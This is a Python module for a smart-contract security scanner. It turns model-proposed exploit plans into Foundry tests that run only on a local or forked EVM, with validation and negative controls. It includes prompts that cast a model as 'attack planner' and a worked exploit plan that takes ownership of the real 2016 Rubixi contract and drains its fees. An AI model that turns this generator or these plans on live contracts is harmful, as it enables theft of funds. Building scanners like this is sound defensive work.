#!/usr/bin/env python3
"""Cockroach real fork execution (phase 6).

Pipeline: cockroach/Hermes attack plan (structured JSON) ->
generated Foundry test -> forge executed LOCALLY (local EVM or
fork; never a mainnet transaction) -> verdict.

L3 is earned ONLY when the exploit test passes against the
vulnerable variant AND the same exploit fails/reverts against the
guarded variant (negative control). Anything else stays L2
(simulation) or inconclusive. A model (Hermes/DeepSeek) may
PROPOSE the plan; deterministic forge execution decides the
verdict — model output is never proof.

Zero-dependency scan fallback: importing this module needs only
the stdlib; forge/Hermes absence yields an honest "unavailable"
verdict, never a crash and never a claimed proof.
"""
import json
import os
import re
import shutil
import subprocess
import tempfile

ATTACKER = "address(0xA77AC6)"
_IDENT = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*$")
_SIG = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*\((address|uint256|uint|bool|"
                  r"bytes32)?(,(address|uint256|uint|bool|bytes32))*\)$")
_ARG_TYPES = ("address", "uint256", "uint", "bool", "bytes32")


def validate_plan(plan):
    """Validate a structured attack plan. Returns (ok, errors).

    Plan: {finding_id, contract, safe_contract, call: {signature,
    args:[{type,value}]}, assert: {getter, args, equals|at_least}}
    Args values: "ATTACKER" placeholder or literal int/bool/0x..
    """
    errs = []
    if not isinstance(plan, dict):
        return False, ["plan is not an object"]
    for k in ("contract", "call", "assert"):
        if k not in plan:
            errs.append(f"missing {k}")
    if errs:
        return False, errs
    if not _IDENT.match(str(plan["contract"])):
        errs.append("contract name invalid")
    if plan.get("safe_contract") and not _IDENT.match(
            str(plan["safe_contract"])):
        errs.append("safe_contract name invalid")
    call = plan["call"] or {}
    if not _SIG.match(str(call.get("signature", ""))):
        errs.append("call.signature invalid or unsupported types")
    for a in call.get("args", []):
        if not isinstance(a, dict) or a.get("type") not in _ARG_TYPES:
            errs.append(f"call arg invalid: {a!r}")
    asrt = plan["assert"] or {}
    if not _SIG.match(str(asrt.get("getter", ""))):
        errs.append("assert.getter invalid")
    if "equals" not in asrt and "at_least" not in asrt:
        errs.append("assert needs equals or at_least")
    return (not errs), errs


def parse_hermes_plan(text):
    """Extract+validate a JSON plan from Hermes/model output.
    Returns (plan_or_None, errors). Model text is untrusted data:
    only the validated structure is used, never prose claims."""
    if not text:
        return None, ["empty model output"]
    m = re.search(r"\{.*\}", text, re.S)
    if not m:
        return None, ["no JSON object in model output"]
    try:
        plan = json.loads(m.group(0))
    except ValueError as e:
        return None, [f"JSON parse failed: {e}"]
    ok, errs = validate_plan(plan)
    return (plan if ok else None), errs


def hermes_prompt(finding, source_excerpt):
    """Prompt asking Hermes to PROPOSE a structured plan only."""
    return (
        "You are the attack planner for a local security scanner. "
        "Propose ONE structured exploit plan as JSON only, no prose. "
        "It will be executed deterministically on a local fork; your "
        "output is a proposal, not proof. Schema: {\"finding_id\": str, "
        "\"contract\": str, \"safe_contract\": str|null, \"call\": "
        "{\"signature\": \"fn(address,uint256)\", \"args\": [{\"type\": "
        "\"address|uint256|bool\", \"value\": \"ATTACKER\"|number}]}, "
        "\"assert\": {\"getter\": \"shares(address)\", \"args\": [...], "
        "\"at_least\": number}}. Finding: "
        + json.dumps({k: finding.get(k) for k in
                      ("id", "title", "evidence")})[:800]
        + "\nSource excerpt:\n" + (source_excerpt or "")[:3000])


def _sol_arg(a):
    t, v = a["type"], a.get("value")
    if v == "ATTACKER":
        return "ATTACKER"
    if t == "address":
        if not re.match(r"^0x[0-9a-fA-F]{40}$", str(v)):
            raise ValueError(f"bad address arg {v!r}")
        return str(v)
    if t == "bool":
        return "true" if v else "false"
    if t == "bytes32":
        if not re.match(r"^0x[0-9a-fA-F]{64}$", str(v)):
            raise ValueError("bad bytes32 arg")
        return str(v)
    return str(int(v))


def _call_expr(target, spec):
    sig = spec["signature"]
    args = ", ".join(_sol_arg(a) for a in spec.get("args", []))
    return (f'abi.encodeWithSignature("{sig}"'
            + (f", {args}" if args else "") + ")")


def generate_fork_test(plan, source):
    """Solidity test embedding `source`, deploying vulnerable +
    safe variants, attacker executes plan.call, assert getter."""
    ok, errs = validate_plan(plan)
    if not ok:
        raise ValueError("; ".join(errs))
    # strip pragmas/licenses from embedded source, keep contracts
    body = re.sub(r"// SPDX[^\n]*\n|pragma solidity[^;]*;", "", source)
    call = _call_expr("t", plan["call"])
    asrt = plan["assert"]
    gargs = ", ".join(_sol_arg(a) for a in asrt.get("args", []))
    gsig = asrt["getter"]
    if "equals" in asrt:
        check = f"require(got == {int(asrt['equals'])}, \"assert\");"
    else:
        check = f"require(got >= {int(asrt['at_least'])}, \"assert\");"
    safe = plan.get("safe_contract")
    neg = ""
    if safe:
        neg = f"""
    function testNegativeControl() public {{
        {safe} t = new {safe}();
        vm.prank(ATTACKER);
        (bool ok2, ) = address(t).call({call});
        require(!ok2, "negative control: exploit succeeded on safe");
    }}"""
    return f"""// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
// HabitScanner cockroach fork execution — LOCAL ONLY, never mainnet.
{body}
interface Vm {{ function prank(address) external; }}
contract CockroachForkTest {{
    Vm constant vm = Vm(0x7109709ECfa91a80626fF3989D68f67F5b1DD12D);
    address constant ATTACKER = {ATTACKER};
    function testExploit() public {{
        {plan["contract"]} t = new {plan["contract"]}();
        vm.prank(ATTACKER);
        (bool ok1, ) = address(t).call({call});
        require(ok1, "exploit call reverted");
        (bool okg, bytes memory ret) = address(t).staticcall(
            abi.encodeWithSignature("{gsig}"{", " + gargs if gargs else ""}));
        require(okg && ret.length >= 32, "getter failed");
        uint256 got = abi.decode(ret, (uint256));
        {check}
    }}{neg}
}}
"""


def _forge_bin():
    p = shutil.which("forge") or os.path.expanduser("~/.foundry/bin/forge")
    return p if os.path.exists(p) else None


def execute_plan(plan, source, timeout=180):
    """Execute plan locally with forge. Returns verdict dict.
    L3 only if exploit passes AND negative control passes
    (i.e. exploit reverts on safe variant). No safe variant ->
    capped at L2/inconclusive, honestly."""
    ok, errs = validate_plan(plan)
    if not ok:
        return {"verdict": "inconclusive", "tier": "L2",
                "reason": "invalid plan: " + "; ".join(errs)}
    forge = _forge_bin()
    if not forge:
        return {"verdict": "unavailable", "tier": "L2",
                "reason": "forge not installed; simulation only"}
    sol = generate_fork_test(plan, source)
    with tempfile.TemporaryDirectory() as td:
        os.makedirs(f"{td}/test")
        with open(f"{td}/foundry.toml", "w") as fh:
            fh.write('[profile.default]\nsrc="src"\ntest="test"\n'
                     'out="out"\nsolc="0.8.24"\n')
        os.makedirs(f"{td}/src")
        with open(f"{td}/test/CockroachFork.t.sol", "w") as fh:
            fh.write(sol)
        try:
            p = subprocess.run(
                [forge, "test", "--match-contract", "CockroachForkTest",
                 "-vv"], cwd=td, capture_output=True, text=True,
                timeout=timeout)
        except subprocess.TimeoutExpired:
            return {"verdict": "inconclusive", "tier": "L2",
                    "reason": "forge timeout"}
        out = p.stdout + p.stderr
    exploit = "[PASS] testExploit" in out
    neg = "[PASS] testNegativeControl" in out
    has_safe = bool(plan.get("safe_contract"))
    if exploit and has_safe and neg:
        return {"verdict": "fork-proven", "tier": "L3",
                "exploit_pass": True, "negative_control_pass": True,
                "reason": "exploit passed locally; reverted on safe"}
    if exploit and not has_safe:
        return {"verdict": "exploit-executed-no-control", "tier": "L2",
                "exploit_pass": True, "negative_control_pass": False,
                "reason": "no safe variant; L3 requires negative control"}
    return {"verdict": "not-proven", "tier": "L2",
            "exploit_pass": exploit, "negative_control_pass": neg,
            "reason": "exploit did not pass locally",
            "forge_tail": out[-800:]}


DEMO_SOURCE = """
contract VulnerableVault {
    mapping(address => uint256) public shares;
    function mint(address to, uint256 amt) external { shares[to] += amt; }
}
contract SafeVault {
    address public owner = msg.sender;
    mapping(address => uint256) public shares;
    function mint(address to, uint256 amt) external {
        require(msg.sender == owner, "not owner");
        shares[to] += amt;
    }
}
"""

DEMO_PLAN = {
    "finding_id": "deep-unguarded-mint",
    "contract": "VulnerableVault", "safe_contract": "SafeVault",
    "call": {"signature": "mint(address,uint256)", "args": [
        {"type": "address", "value": "ATTACKER"},
        {"type": "uint256", "value": 1000000}]},
    "assert": {"getter": "shares(address)", "args": [
        {"type": "address", "value": "ATTACKER"}], "at_least": 1000000},
}


# ------------------------------------------------------------------
# Phase 7: mainnet fork-state execution.
#
# HARD BOUNDARY: the exploit runs ONLY inside a local fork EVM
# (forge createSelectFork against a read-only public RPC). Nothing
# is signed, broadcast, or sent to mainnet; there are no keys.
# The RPC endpoint is operator-supplied (argument or env
# HABITSCANNER_FORK_RPC), never taken from the (untrusted) plan,
# and never embedded in generated code (read via vm.envString).
# ------------------------------------------------------------------

_ADDR = re.compile(r"^0x[0-9a-fA-F]{40}$")
_MAX_STEPS = 16
_ASSERT_KINDS = ("eth_profit_at_least", "getter",
                 "storage_slot_equals_attacker")


def _validate_steps(steps, errs, label):
    if not isinstance(steps, list) or not steps:
        errs.append(f"{label} must be a non-empty list")
        return
    if len(steps) > _MAX_STEPS:
        errs.append(f"{label} exceeds {_MAX_STEPS} steps")
    for i, s in enumerate(steps):
        if not isinstance(s, dict):
            errs.append(f"{label}[{i}] not an object")
            continue
        if not _SIG.match(str(s.get("signature", ""))):
            errs.append(f"{label}[{i}].signature invalid")
        for a in s.get("args", []):
            if not isinstance(a, dict) or a.get("type") not in _ARG_TYPES:
                errs.append(f"{label}[{i}] arg invalid: {a!r}")
        if s.get("target") and not _ADDR.match(str(s["target"])):
            errs.append(f"{label}[{i}].target invalid")
        if s.get("expect", "success") not in ("success", "revert"):
            errs.append(f"{label}[{i}].expect invalid")
        v = s.get("value_wei", 0)
        if not isinstance(v, int) or v < 0:
            errs.append(f"{label}[{i}].value_wei invalid")


def validate_mainnet_plan(plan):
    """Plan: {mode:'mainnet-fork', target, fork_block:int|null,
    steps:[{signature,args,value_wei?,target?,expect?}],
    asserts:[{kind,...}], negative_control:{steps:[...]}|null}"""
    errs = []
    if not isinstance(plan, dict):
        return False, ["plan is not an object"]
    if plan.get("mode") != "mainnet-fork":
        errs.append("mode must be 'mainnet-fork'")
    if not _ADDR.match(str(plan.get("target", ""))):
        errs.append("target must be an address")
    fb = plan.get("fork_block")
    if fb is not None and (not isinstance(fb, int) or fb <= 0):
        errs.append("fork_block must be a positive int or null")
    if "rpc" in plan or "rpc_url" in plan:
        errs.append("rpc must be operator-supplied, not in plan")
    _validate_steps(plan.get("steps"), errs, "steps")
    asserts = plan.get("asserts")
    if not isinstance(asserts, list) or not asserts:
        errs.append("asserts must be a non-empty list")
    else:
        for i, a in enumerate(asserts):
            if not isinstance(a, dict) or a.get("kind") not in _ASSERT_KINDS:
                errs.append(f"asserts[{i}].kind invalid")
                continue
            if a["kind"] == "eth_profit_at_least":
                if not isinstance(a.get("wei"), int) or a["wei"] <= 0:
                    errs.append(f"asserts[{i}].wei must be positive int")
            elif a["kind"] == "getter":
                if not _SIG.match(str(a.get("getter", ""))):
                    errs.append(f"asserts[{i}].getter invalid")
                if not any(k in a for k in
                           ("equals", "at_least", "delta_at_least")):
                    errs.append(f"asserts[{i}] needs equals/at_least/"
                                "delta_at_least")
                if a.get("target") and not _ADDR.match(str(a["target"])):
                    errs.append(f"asserts[{i}].target invalid")
            elif a["kind"] == "storage_slot_equals_attacker":
                if not isinstance(a.get("slot"), int) or a["slot"] < 0:
                    errs.append(f"asserts[{i}].slot invalid")
    nc = plan.get("negative_control")
    if nc is not None:
        if not isinstance(nc, dict):
            errs.append("negative_control must be an object or null")
        else:
            _validate_steps(nc.get("steps"), errs,
                            "negative_control.steps")
    return (not errs), errs


def _step_sol(step, default_target):
    target = step.get("target") or default_target
    call = _call_expr(target, step)
    value = int(step.get("value_wei", 0))
    val = f"{{value: {value}}}" if value else ""
    expect = step.get("expect", "success")
    check = ("require(!ok, \"step unexpectedly succeeded\");"
             if expect == "revert" else
             "require(ok, \"step reverted\");")
    return (f"        vm.prank(ATTACKER);\n"
            f"        {{ (bool ok, ) = {target}.call{val}({call}); "
            f"{check} }}\n")


def _asserts_sol(plan):
    """Returns (before_capture, met_expression) solidity fragments.
    before_capture runs pre-steps; met is a bool expression."""
    target = plan["target"]
    before = ["        uint256 ethBefore = ATTACKER.balance;"]
    conds = []
    for i, a in enumerate(plan["asserts"]):
        if a["kind"] == "eth_profit_at_least":
            conds.append(
                f"(ATTACKER.balance >= ethBefore + {int(a['wei'])})")
        elif a["kind"] == "storage_slot_equals_attacker":
            conds.append(
                f"(address(uint160(uint256(vm.load({target}, "
                f"bytes32(uint256({int(a['slot'])})))))) == ATTACKER)")
        else:  # getter
            gt = a.get("target") or target
            gargs = ", ".join(_sol_arg(x) for x in a.get("args", []))
            call = (f'abi.encodeWithSignature("{a["getter"]}"'
                    + (f", {gargs}" if gargs else "") + ")")
            before.append(
                f"        uint256 g{i}Before = _getter({gt}, {call});")
            if "delta_at_least" in a:
                conds.append(
                    f"(_getter({gt}, {call}) >= g{i}Before + "
                    f"{int(a['delta_at_least'])})")
            elif "equals" in a:
                conds.append(
                    f"(_getter({gt}, {call}) == {int(a['equals'])})")
            else:
                conds.append(
                    f"(_getter({gt}, {call}) >= {int(a['at_least'])})")
    return "\n".join(before), " && ".join(conds)


def generate_mainnet_fork_test(plan):
    ok, errs = validate_mainnet_plan(plan)
    if not ok:
        raise ValueError("; ".join(errs))
    target = plan["target"]
    fb = plan.get("fork_block")
    fork = (f'vm.createSelectFork(vm.envString("HABITSCANNER_FORK_RPC")'
            + (f", {int(fb)}" if fb else "") + ");")
    before, met = _asserts_sol(plan)
    steps = "".join(_step_sol(s, target) for s in plan["steps"])
    neg = ""
    nc = plan.get("negative_control")
    if nc:
        csteps = "".join(_step_sol(s, target) for s in nc["steps"])
        neg = f"""
    function testNegativeControl() public {{
        {fork}
        vm.deal(ATTACKER, 100 ether);
{before}
{csteps}        require(!({met}), "negative control: asserts met");
    }}"""
    return f"""// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
// HabitScanner cockroach mainnet-fork execution.
// LOCAL FORK ONLY: state is read via RPC, every call executes in
// the local fork EVM. Nothing is signed or broadcast to mainnet.
interface Vm {{
    function prank(address) external;
    function deal(address, uint256) external;
    function envString(string calldata) external view returns (string memory);
    function createSelectFork(string calldata) external returns (uint256);
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function load(address, bytes32) external view returns (bytes32);
}}
contract CockroachMainnetForkTest {{
    Vm constant vm = Vm(0x7109709ECfa91a80626fF3989D68f67F5b1DD12D);
    address constant ATTACKER = {ATTACKER};
    function _getter(address t, bytes memory data)
        internal view returns (uint256)
    {{
        (bool ok, bytes memory ret) = t.staticcall(data);
        require(ok && ret.length >= 32, "getter failed");
        return abi.decode(ret, (uint256));
    }}
    function testExploit() public {{
        {fork}
        vm.deal(ATTACKER, 100 ether);
{before}
{steps}        require({met}, "asserts not met");
    }}{neg}
}}
"""


_RPC_FAIL = re.compile(
    r"createSelectFork|fork|rpc|http|connection|timed out|"
    r"archive|missing trie|header not found", re.I)


def execute_mainnet_plan(plan, rpc_url=None, timeout=300):
    """Execute a mainnet-fork plan in a LOCAL fork EVM only.
    rpc_url: operator-supplied read-only endpoint (or env
    HABITSCANNER_FORK_RPC). No signing/broadcast ever occurs.
    L3 only if exploit asserts met AND negative control asserts
    NOT met on the same fork state."""
    ok, errs = validate_mainnet_plan(plan)
    if not ok:
        return {"verdict": "inconclusive", "tier": "L2",
                "reason": "invalid plan: " + "; ".join(errs)}
    rpc = rpc_url or os.environ.get("HABITSCANNER_FORK_RPC")
    if not rpc:
        return {"verdict": "unavailable", "tier": "L2",
                "reason": "no fork RPC supplied (env "
                          "HABITSCANNER_FORK_RPC); simulation only"}
    forge = _forge_bin()
    if not forge:
        return {"verdict": "unavailable", "tier": "L2",
                "reason": "forge not installed; simulation only"}
    sol = generate_mainnet_fork_test(plan)
    env = dict(os.environ, HABITSCANNER_FORK_RPC=rpc)
    with tempfile.TemporaryDirectory() as td:
        os.makedirs(f"{td}/test")
        os.makedirs(f"{td}/src")
        with open(f"{td}/foundry.toml", "w") as fh:
            fh.write('[profile.default]\nsrc="src"\ntest="test"\n'
                     'out="out"\nsolc="0.8.24"\n')
        with open(f"{td}/test/CockroachMainnetFork.t.sol", "w") as fh:
            fh.write(sol)
        try:
            p = subprocess.run(
                [forge, "test", "--match-contract",
                 "CockroachMainnetForkTest", "-vv"], cwd=td,
                capture_output=True, text=True, timeout=timeout,
                env=env)
        except subprocess.TimeoutExpired:
            return {"verdict": "unavailable", "tier": "L2",
                    "reason": "forge fork timeout (RPC slow?)"}
        out = p.stdout + p.stderr
    exploit = "[PASS] testExploit" in out
    neg = "[PASS] testNegativeControl" in out
    has_nc = bool(plan.get("negative_control"))
    base = {"target": plan["target"], "fork_block": plan.get("fork_block"),
            "exploit_pass": exploit, "negative_control_pass": neg}
    if exploit and has_nc and neg:
        return dict(base, verdict="fork-proven", tier="L3",
                    reason="multi-step exploit asserts met on local "
                           "mainnet fork; negative control asserts "
                           "not met on same state")
    if exploit and not has_nc:
        return dict(base, verdict="exploit-executed-no-control",
                    tier="L2",
                    reason="no negative control; L3 requires it")
    if not exploit and _RPC_FAIL.search(out) and \
            "[FAIL" not in out.split("testExploit")[0][-200:]:
        # fork never got going: RPC/archive failure, not a verdict
        if "asserts not met" not in out and "step reverted" not in out:
            return dict(base, verdict="unavailable", tier="L2",
                        reason="fork RPC unavailable/archive state "
                               "unreachable", forge_tail=out[-800:])
    return dict(base, verdict="not-proven", tier="L2",
                reason="exploit asserts not met on fork",
                forge_tail=out[-800:])


def hermes_mainnet_prompt(finding, target, fork_block):
    return (
        "You are the attack planner for a local security scanner. "
        "Propose ONE structured mainnet-fork exploit plan as JSON "
        "only, no prose. It executes deterministically in a LOCAL "
        "fork EVM (never broadcast); your output is a proposal, "
        "not proof. Schema: {\"mode\": \"mainnet-fork\", \"target\": "
        "\"0x...\", \"fork_block\": int|null, \"steps\": "
        "[{\"signature\": \"fn(address,uint256)\", \"args\": "
        "[{\"type\": \"address|uint256|bool\", \"value\": "
        "\"ATTACKER\"|number}], \"value_wei\": 0}], \"asserts\": "
        "[{\"kind\": \"eth_profit_at_least\", \"wei\": number}], "
        "\"negative_control\": {\"steps\": [...]}}. "
        f"Target: {target} fork_block: {fork_block}. Finding: "
        + json.dumps({k: finding.get(k) for k in
                      ("id", "title", "evidence")})[:800])


# Historical demo: Rubixi (2016), misnamed constructor
# DynamicPyramid() sets creator=msg.sender for anyone; then
# collectAllFees() pays accumulated fees to creator. At block
# 1,200,000 creator was still the deployer, collectedFees
# ~2.29 ETH, contract balance ~3.64 ETH (archive state read via
# public RPC, 2026-12-31). Negative control: collectAllFees()
# alone pays the attacker nothing.
DEMO_MAINNET_PLAN = {
    "finding_id": "unguarded-initialize-rubixi-2016",
    "mode": "mainnet-fork",
    "target": "0xe82719202e5965Cf5D9B6673B7503a3b92DE20be",
    "fork_block": 1200000,
    "steps": [
        {"signature": "DynamicPyramid()", "args": []},
        {"signature": "collectAllFees()", "args": []},
    ],
    "asserts": [
        {"kind": "storage_slot_equals_attacker", "slot": 5},
        {"kind": "eth_profit_at_least", "wei": 10 ** 18},
    ],
    "negative_control": {"steps": [
        {"signature": "collectAllFees()", "args": []},
    ]},
}
